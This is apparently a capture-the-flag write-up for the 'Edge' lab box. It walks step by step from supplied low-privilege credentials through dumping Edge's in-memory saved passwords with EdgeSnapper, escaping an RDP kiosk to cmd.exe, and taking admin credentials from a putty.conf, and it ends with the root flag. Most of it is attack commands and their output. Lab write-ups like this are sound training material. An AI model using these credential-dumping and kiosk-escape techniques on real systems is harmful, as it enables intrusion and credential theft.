# Guide — Replicating **Edge** (VantaraOps) end‑to‑end

A **detailed, repeatable** walkthrough for the *Edge* lab (Hack Smarter Labs /
TryHackMe style), plus everything needed to reproduce it on your own instance.

- **Target in this run:** `10.1.52.62` (`VANTARAOPS`, `EC2AMAZ-RF8VAN5`)
- **Attacker:** `10.200.135.17` (`tun0`)
- **OS:** Windows Server 2025 Build 26100 x64 (workgroup `VantaraOps`)
- **Premise:** assumed‑breach — you are handed `jmorris:Fabricat!on2024`
- **Goal:** read `C:\Users\Administrator\Desktop\root.txt`

> Replace `10.1.52.62` with your own instance IP. Evidence screenshots referenced
> below live in [`evidence/`](evidence/) and are embedded inline.

---

## Contents
1. [Prerequisites](#1-prerequisites)
2. [Recon](#2-recon)
3. [Get the `svc_vdi` credential — the "Edge" trick](#3-get-the-svc_vdi-credential--the-edge-trick)
4. [RDP kiosk + escape to a `svc_vdi` shell](#4-rdp-kiosk--escape-to-a-svc_vdi-shell)
5. [`svc_vdi` → `svc_vdi_mgmt` (admin)](#5-svc_vdi--svc_vdi_mgmt-admin)
6. [Capture the flag](#6-capture-the-flag)
7. [Cleanup](#7-cleanup)
8. [Troubleshooting](#8-troubleshooting)
9. [Dead ends & notes](#9-dead-ends--notes)
10. [Cheat sheet](#10-cheat-sheet)

---

## 1. Prerequisites

| Tool | Purpose |
|------|---------|
| `nmap` / `rustscan` | port discovery |
| `nxc` (NetExec) | SMB / WinRM / RDP credential testing & execution |
| `evil-winrm` | interactive WinRM shell |
| `smbclient` | browse / download shares |
| `xfreerdp` (+ `Xvfb`, `xdotool`, `import`) | RDP kiosk interaction & screenshots |
| `x86_64-w64-mingw32-g++` (mingw‑w64) | build EdgeSnapper |
| EdgeSnapper | dump Edge in‑memory saved passwords |

```bash
# Debian/Kali extras used here
sudo apt update
sudo apt install -y xvfb xdotool imagemagick freerdp2-x11 smbclient mingw-w64

# Connect to the lab VPN, then confirm reachability
ip addr show tun0 | grep inet          # your VPN IP (10.200.135.17 in this run)
ping -c1 10.1.52.62
```

---

## 2. Recon

```bash
# Full TCP scan. Ports flap between "filtered"/"open" on this box — retry if needed.
rustscan -b 500 -a 10.1.52.62 --top -- -sC -sV -Pn
#   or
nmap -Pn -p- -T4 --min-rate 2000 10.1.52.62
```

**Expected open ports**

| Port | Service |
|------|---------|
| 135 | msrpc |
| 445 | microsoft-ds (SMB signing enabled, not required) |
| 3389 | ms-wbt-server (RDP) |
| 5985 | wsman (WinRM) — sometimes filtered |
| 49670 | msrpc (dynamic) |

Validate the supplied credentials and enumerate shares / users:

```bash
nxc smb 10.1.52.62 -u jmorris -p 'Fabricat!on2024'
nxc smb 10.1.52.62 -u jmorris -p 'Fabricat!on2024' --shares
nxc smb 10.1.52.62 -u jmorris -p 'Fabricat!on2024' --users
```

Expected (abridged):

```
SMB  10.1.52.62  445  VANTARAOPS  [+] VantaraOps\jmorris:Fabricat!on2024
SMB  10.1.52.62  445  VANTARAOPS  Windows 11 / Server 2025 Build 26100 (signing:True) (Null Auth:True)
```

There is a **READ/WRITE** share named `VantaraOps`. Pull it:

```bash
mkdir -p evidence/share && cd evidence/share
smbclient //10.1.52.62/VantaraOps -U 'VantaraOps\jmorris%Fabricat!on2024' \
  -c 'recurse ON; prompt OFF; mget *'
```

The share is **flavour only** (org chart, schedules, a password policy, etc.). It
contains **no flag and no admin password**, but it confirms an "Ops Portal" and
the `svc_vdi` kiosk account — useful direction.

> **Important false positive:** `nxc winrm ... -u jmorris` may print
> `(Pwn3d!)`. That is **not** real admin. Check `whoami /priv` — jmorris only has
> `SeChangeNotifyPrivilege` + `SeIncreaseWorkingSetPrivilege` and is a member of
> *Remote Management Users*, not *Administrators*. jmorris can run commands but
> cannot read admin profiles or manage services.

```bash
nxc winrm 10.1.52.62 -u jmorris -p 'Fabricat!on2024' -x 'whoami /priv'
```

Also note: as `jmorris`, NetExec's WinRM **shell type must be `powershell`**
(`-x` runs cmd and fails). Only an actual admin can use the `cmd` shell type.

---

## 3. Get the `svc_vdi` credential — the "Edge" trick

**Why it works.** Researcher *Tom Jøran Sønstebyseter Rønning* found that
Microsoft Edge decrypts **every saved password into cleartext in process memory
at startup** and keeps it there for the whole session — even for sites the user
never visits. A low‑privileged user who can run code on the box can therefore
read those in‑memory secrets. This is the whole theme of the "Edge" room (and it
is why the account seeder is called `EdgeCredSeeder.cs`).

### 3a. Build EdgeSnapper (the intended route)

```bash
# Clone and build (mingw-w64). If the build fails on a missing processsnapshot.h,
# drop that header next to the source and add -I. to the compile line:
#   curl -O https://raw.githubusercontent.com/mingw-w64/mingw-w64/master/mingw-w64-headers/include/processsnapshot.h
x86_64-w64-mingw32-g++ edgeSnapper.cpp -I. -o edgeSnapper.exe \
  -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
```

Run it as `jmorris` while Edge is running:

```bash
evil-winrm -i 10.1.52.62 -u jmorris -p 'Fabricat!on2024'
# inside the shell:
upload edgeSnapper.exe
./edgeSnapper.exe
```

Expected output:

```
https://ops.vantara-industries.local/login
    svc_vdi : V@ntara#Ops1
```

### 3b. Alternative we actually used to *verify* the same secret

In this run EdgeSnapper was **not** executed against the box; instead the same
credential was independently confirmed from the portal source, which hard‑codes
it:

```bash
nxc winrm 10.1.52.62 -u jmorris -p 'Fabricat!on2024' -x \
 'Get-Content "C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.cs" | Select-String "V@ntara|svc_vdi"'
```

Expected hit:

```
if (userBox.Text.Trim().ToLower() == "svc_vdi" && passBox.Password == "V@ntara#Ops1")
```

Both routes yield the **same** secret: `svc_vdi : V@ntara#Ops1`.

### 3c. Validate over SMB / RDP

```bash
nxc smb 10.1.52.62 -u svc_vdi -p 'V@ntara#Ops1'
nxc rdp 10.1.52.62 -u svc_vdi -p 'V@ntara#Ops1'
```

Expected:

```
SMB  [+] VantaraOps\svc_vdi:V@ntara#Ops1
RDP  [+] VantaraOps\svc_vdi:V@ntara#Ops1
```

---

## 4. RDP kiosk + escape to a `svc_vdi` shell

`svc_vdi` is a member of **Remote Desktop Users** (jmorris is not). Use a private
virtual X display so you can drive and screenshot the session reliably:

```bash
Xvfb :99 -screen 0 1280x800x24 &
export DISPLAY=:99
xfreerdp /v:10.1.52.62 /u:svc_vdi /p:'V@ntara#Ops1' /d:VANTARAOPS \
         /cert:ignore /sec:nla /auth-pkg-list:none,ntlm /size:1280x800 &
sleep 15
import -window root evidence/g_login.png
```

You land on the **"Plant Operations VDI — Secure Remote Terminal"** login
(kiosk):

![VDI kiosk login](evidence/g_login.png)

Log in with `svc_vdi` / `V@ntara#Ops1`. You get the **Plant Operations** control
center (System Overview):

![Portal dashboard](evidence/g_dash.png)

`svc_vdi`'s shell is pinned to this portal (HKCU `Winlogon\Shell`), Task
Manager / Run / Logoff are disabled, and a watchdog restarts the portal if it
exits.

### 4a. Trigger the escape vector

1. Left menu → **Contact Support**.
2. Click the **Vendor Support Portal** link
   (`https://support.vantara-industries.com/portal/releases/4.2.1`).
3. Its handler runs `Topmost = false; Process.Start(url, UseShellExecute=true)`
   — this drops the kiosk's always‑on‑top and opens the default browser (**Edge**)
   as `svc_vdi`. (The source even comments this as the *ESCAPE VECTOR*.) The DNS
   name does not resolve — you still get a browser, which is all you need.

![Contact Support page with Vendor Support Portal link](evidence/g_support.png)

Because the watchdog can briefly re‑raise the portal, you may see several stacked
portal windows. Click the Support link on **each**, or Alt‑Tab, until **Edge** is
on top:

![Edge opened as svc_vdi](evidence/g_edge.png)

### 4b. From Edge to a real shell

Two working methods:

**Method A — file‑dialog location bar (used here):**
1. In Edge press **Ctrl+O** to open the *Open* dialog.
2. Focus the dialog's location/breadcrumb bar with **Alt+D**.
3. Type the full path to cmd and press **Enter**:
   ```
   C:\Windows\System32\cmd.exe
   ```

![Edge Open dialog / location bar](evidence/g_opendlg.png)

**Method B — address‑bar download (vendor write‑up):** type
`C:\windows\system32\cmd.exe` into Edge's address bar; Edge "downloads" cmd.exe;
click the downloaded item to open a terminal.

Either way you now have an interactive `cmd.exe` **as `svc_vdi`**:

![Interactive cmd.exe as svc_vdi](evidence/g_cmd2.png)

Verify:

```
whoami      ->  vantaraops\svc_vdi
```

> **Dead end documented:** `svc_vdi` is **not** admin and **cannot start/stop
> services**. The `VantaraMonitor` SYSTEM service directory is writable by
> `svc_vdi`, but the service ACL grants Interactive Users **query only**
> (`OpenService ... FAILED 5`), and the running image is locked — so the
> binary‑swap privesc is **not** the path for this box. The intended route is the
> PuTTY config below.

---

## 5. `svc_vdi` → `svc_vdi_mgmt` (admin)

The workgroup is `VantaraOps`, so `svc_vdi`'s real profile is **domain‑suffixed**:
`C:\Users\svc_vdi.VANTARAOPS`. A PuTTY session export there leaks the management
account.

From the `svc_vdi` cmd shell:

```
type C:\Users\svc_vdi.VANTARAOPS\Documents\putty.conf
```

![putty.conf revealing svc_vdi_mgmt credentials](evidence/g_putty3.png)

Relevant lines:

```
UserName  = "svc_vdi_mgmt"
Password  = "56tyghbn%^TYGHBN"
HostName  = 10.10.10.25   (SSH, port 22)
```

So the local management account is:

```
svc_vdi_mgmt : 56tyghbn%^TYGHBN
```

Confirm it is a **local administrator**:

```bash
nxc smb   10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
nxc winrm 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
#   [+] VantaraOps\svc_vdi_mgmt:56tyghbn%^TYGHBN (Pwn3d!)

evil-winrm -i 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
```

```
net localgroup administrators
#   Administrator
#   svc_vdi_mgmt
```

With an admin account, NetExec's WinRM **cmd shell type now works** (`-x` runs
directly in cmd).

---

## 6. Capture the flag

```bash
nxc winrm 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN' -x \
  'type C:\Users\Administrator\Desktop\root.txt'
```

```
1ts_N0t_a_BuG_1ts_a_F3atur3
```

The file is **UTF‑16LE with a BOM and CRLF** (60 bytes):

```
00000000: fffe 3100 7400 7300 5f00 4e00 3000 7400  ..1.t.s._.N.0.t.
00000010: 5f00 6100 5f00 4200 7500 4700 5f00 3100  _.a._.B.u.G._.1.
00000020: 7400 7300 5f00 6100 5f00 4600 3300 6100  t.s._.a._.F.3.a.
00000030: 7400 7500 7200 3300 0d00 0a00            t.u.r.3.....
```

Proof artefact: [`evidence/proof_admin_root.txt`](evidence/proof_admin_root.txt)
(`whoami`, `net localgroup administrators`, `root.txt`) and
[`evidence/flag_root.txt`](evidence/flag_root.txt).

> This box has **only one flag** — `root.txt`. There is **no separate user flag**
> (`svc_vdi`'s and `jmorris`'s Desktops contain only default `.url` shortcuts and
> an Edge shortcut).

---

## 7. Cleanup

Delete everything you uploaded to the share and leave no accounts behind:

```bash
# jmorris can delete files it created:
smbclient //10.1.52.62/VantaraOps -U 'VantaraOps\jmorris%Fabricat!on2024' -c \
 'del payload.exe; del run.bat; del diag2.bat; del enum.ps1; del scan.ps1; del test.bat'

# files owned by other users need admin delete:
nxc winrm 10.1.52.62 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN' -x \
 'del /q C:\VantaraOps\run_out.txt C:\VantaraOps\diag2_out.txt C:\VantaraOps\root.txt'
```

Confirm the share is clean (`smbclient ... -c 'ls'`). In this run:
`clean (no attacker artifacts)`. **No users were created and no service binary
was modified.**

---

## 8. Troubleshooting

| Symptom | Fix |
|---------|-----|
| Ports 5985/49670 show `filtered` in one scan | Firewall flaps; re‑run the scan / retry a few seconds later. |
| `nxc winrm -u jmorris -x` → "no 'Invoke' rights ... (shell type: cmd)" | jmorris is PowerShell‑only; omit `-x` or use `evil-winrm`. |
| `nxc winrm -u jmorris` prints `(Pwn3d!)` | False positive — verify with `whoami /priv`; jmorris is not admin. |
| RDP can't see the session | Use `Xvfb :99` + `export DISPLAY=:99`; your local `:0` may be locked. |
| Portal keeps re‑appearing on top of Edge | Watchdog re‑raises it; click the Vendor Support link on **each** stacked portal / Alt‑Tab to Edge. |
| Ctrl+O dialog doesn't accept the path | Click into the dialog first, then **Alt+D** to focus the location bar, then type the full path. |
| `type ...\svc_vdi\Documents\putty.conf` → "system cannot find" | Use the domain‑suffixed profile `C:\Users\svc_vdi.VANTARAOPS\Documents\putty.conf`. |
| `OpenService ... FAILED 5` on `VantaraMonitor` | Expected — `svc_vdi` has query‑only rights (dead end; ignore). |

---

## 9. Dead ends & notes

- **`VantaraMonitor` service‑swap:** writable directory, but `svc_vdi` cannot
  start/stop the service (ACL = query only) and the image is locked. Not the path.
- **`jmorris` "Pwn3d!"**: false positive; low privilege only.
- **Share contents:** flavour / intel only — no credentials, no flag.
- **`putty.conf` location:** `svc_vdi.VANTARAOPS`, **not** `svc_vdi\Documents`,
  because of the `VantaraOps` workgroup suffix.
- **Only one flag** on the box (`root.txt`).

---

## 10. Cheat sheet

```text
Target        : 10.1.52.62  (VANTARAOPS / EC2AMAZ-RF8VAN5, Server 2025 26100)
Ports         : 135, 445, 3389, 5985, 49670
Share         : VantaraOps (READ,WRITE) — flavour only

jmorris       : Fabricat!on2024        low priv / Remote Management Users
svc_vdi       : V@ntara#Ops1           Edge in-memory creds OR portal source; kiosk
svc_vdi_mgmt  : 56tyghbn%^TYGHBN       svc_vdi.VANTARAOPS\Documents\putty.conf; ADMIN

root flag     : 1ts_N0t_a_BuG_1ts_a_F3atur3
                C:\Users\Administrator\Desktop\root.txt (UTF-16LE, 60 bytes)
```
